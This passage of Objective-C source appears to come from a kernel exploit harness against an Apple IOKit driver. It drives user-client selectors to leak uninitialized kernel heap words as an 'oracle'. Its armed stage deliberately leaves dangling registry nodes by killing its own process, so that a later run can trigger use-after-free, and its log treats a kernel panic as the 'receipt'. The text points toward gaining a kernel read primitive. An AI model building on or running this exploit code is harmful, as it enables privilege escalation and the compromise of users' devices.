                kern_return_t rx = sMethod ? sMethod(conn, 15, decx, 2, NULL, 0, NULL, &dN, NULL, NULL)
                                           : (kern_return_t)0xe00002c7;
                O([NSString stringWithFormat:@"[A] sel-15 {sid=%u, %d} round %d -> kr=%#x",
                   sid, d, round, (unsigned)rx]);
                for (int i = 0; i < 2 && !got; i++) got = p199_drain(wp, &m);
            }
        } else {
            for (int round = 0; round < 4 && !got; round++) {
                uint64_t dec0[2] = { sid, 0 };
                uint32_t dN = 0;
                kern_return_t r0 = sMethod ? sMethod(conn, 15, dec0, 2, NULL, 0, NULL, &dN, NULL, NULL)
                                           : (kern_return_t)0xe00002c7;
                O([NSString stringWithFormat:@"[A] sel-15 {sid=%u, 0} round %d -> kr=%#x", sid, round, (unsigned)r0]);
                for (int i = 0; i < 2 && !got; i++) got = p199_drain(wp, &m);
                if (got) break;
                uint64_t dec1[2] = { sid, 1 };
                kern_return_t r1 = sMethod ? sMethod(conn, 15, dec1, 2, NULL, 0, NULL, &dN, NULL, NULL)
                                           : (kern_return_t)0xe00002c7;
                O([NSString stringWithFormat:@"[A] sel-15 {sid=%u, 1} round %d -> kr=%#x", sid, round, (unsigned)r1]);
                for (int i = 0; i < 2 && !got; i++) got = p199_drain(wp, &m);
            }
        }
        for (int i = 0; i < 10 && !got; i++) got = p199_drain(wp, &m);
        if (got) {
            O([NSString stringWithFormat:@"=== CLEAN-FANOUT RECEIPT: msgh_id=0x%x msgh_size=0x%x (%@ record "
                                      @"layout) — sel-17 REGISTER -> sel-4 ATTACH -> sel-15 DECREMENT -> "
                                      @"fanout -> node port (the v7 register-first recipe), end-to-end on "
                                      @"24C65. EXPECTED id 0x35. ===",
               (unsigned)m.msgh_id, (unsigned)m.msgh_size,
               m.msgh_size >= 0x80 ? @"64-bit" : @"32-bit"]);
            [[P007Board shared] recordReceipt:@"fanout_receipt"
                                      detail:[NSString stringWithFormat:@"sel-15 decrement delivered msgh_id 0x%x (size 0x%x) to a registered sel-17 node", (unsigned)m.msgh_id, (unsigned)m.msgh_size]
                                     artifact:@"p199_dangling_log.txt"
                                      source:@"p199"];
            if (m.haveEcho)
                O([NSString stringWithFormat:@"[A] echo {key=0x%llx, sid=%llu} — key 0x1991/2/3 = OUR node "
                                            @"confirmed by the fanout args",
                   (unsigned long long)m.echo[0], (unsigned long long)m.echo[1]]);
            O([NSString stringWithFormat:@"[A] G-words (never initialized by the register path; message "
                                        @"offsets 0x40..0x68): 0x%016llx 0x%016llx 0x%016llx 0x%016llx "
                                        @"0x%016llx",
               (unsigned long long)m.g[0], (unsigned long long)m.g[1], (unsigned long long)m.g[2],
               (unsigned long long)m.g[3], (unsigned long long)m.g[4]]);
            O([NSString stringWithFormat:@"[A] kernel-band qwords in body=%d first=0x%016llx — band>0 = the "
                                        @"uninit-record-words heap oracle (xref §109 #5); hasKread stays "
                                        @"NO until the kread32 gate.",
               m.band, (unsigned long long)m.firstBand]);
            if (m.band > 0) {
                [[P007Board shared] recordReceipt:@"uninit_record_words_oracle"
                                          detail:[NSString stringWithFormat:@"fanout message body carries kernel-band qwords (first=0x%llx)", (unsigned long long)m.firstBand]
                                         artifact:@"p199_dangling_log.txt"
                                          source:@"p199"];
            }
        } else {
            O(@"[A] no notification within 3s of the sel-15 decrement — decode: A1/A3/A5 register krs above "
              @"(which stage still held nodes?), the A4 attach kr (clients[sid] must exist for notifyOne), "
              @"and the sel-15 kr (its not-attached precondition errors BEFORE any trigger)");
        }
        sRel(s);
        /* v4: dereg SHAPE SWEEP — sel-18 (remove-by-key) returned 2c2 on the
           async shape in v3 while sel-17 shape-1 works with the same form;
           sel-18 may be a SYNCHRONOUS selector (shape 0) or take a different
           in-struct. Sweep all four shapes per key, stop on first success. */
        int removed = 0;
        uint64_t keys[] = { 0x1990, 0x1991, 0x1992, 0x1993, 0x1995, 0x1997 };
        for (size_t ki = 0; ki < sizeof(keys)/sizeof(keys[0]); ki++) {
            uint64_t key = keys[ki];
            p199_in24_t dg = { sid, key, sid };
            for (int sh = 0; sh < 4; sh++) {
                kern_return_t dkr = p199_regshape(conn, 18, &dg, sh, wp, YES);
                if (dkr == KERN_SUCCESS) {
                    O([NSString stringWithFormat:@"[A] dereg sel-18 key 0x%llx shape %d -> kr=%#x",
                       (unsigned long long)key, sh, (unsigned)dkr]);
                    removed++; break;
                }
            }
        }
        O([NSString stringWithFormat:@"[A] cleanup: %d/4 nodes removed via sel-18 (unreached nodes "
                                  @"persist until UC stop — swept by the 27.2 reordering, still "
                                  @"clean-by-construction)", removed]);
    } else if (s) {
        sRel(s);
    }

    /* ---------- Stage B: the ARM-GATED unclean death ---------- */
    if (arm) {
        O([NSString stringWithFormat:@"[B] ARMED: registering %d nodes with distinct dup keys, then "
                                  @"SIGKILL — the destructor will skip the registry sweep.", P199_N_DANGLE]);
        int ok = 0;
        mach_port_t wpb = p199_wake();
        for (int i = 0; i < P199_N_DANGLE; i++) {
            p199_in24_t r = { sid, (uint64_t)(0x3000 + i), (uint64_t)(0x3000 + i) };
            if (p199_reg(conn, 17, &r, wpb) == KERN_SUCCESS) ok++;
        }
        O([NSString stringWithFormat:@"[B] registered %d/%d nodes (dangling after death)", ok, P199_N_DANGLE]);
        [[P007Board shared] recordReceipt:@"dangling_armed"
                                  detail:[NSString stringWithFormat:@"stage B registered %d nodes, SIGKILL next — unclean death skips the registry sweep", ok]
                                 artifact:@"p199_dangling.txt"
                                  source:@"p199"];
        [[NSString stringWithFormat:@"%u", sid] writeToFile:dmark atomically:YES encoding:NSUTF8StringEncoding error:nil];
        O([NSString stringWithFormat:@"[B] dangling marker WRITTEN WITH THE DEAD SID=%u (v11: stage C "
                                  @"targets THIS sid's attach+decrement — the fanout whose clients[] "
                                  @"holds the dangling nodes). Registered THIS death: %d (0 = all-poisoned; "
                                  @"the danglers then come from the PRIOR death). Killing self in 1s "
                                  @"(SIGKILL, unclean). NEXT: relaunch, tap p199 — stage C provokes the "
                                  @"fanout TARGETED. Kernel panic = the receipt.", sid, ok]);
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        usleep(1000000);
        kill(getpid(), SIGKILL);
        /* not reached */
    }

    if (wp) mach_port_mod_refs(mach_task_self(), wp, MACH_PORT_RIGHT_RECEIVE, -1);
    sClose(conn);
    O(@"hasKread=NO. Panic = receipt (.ips first).");
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
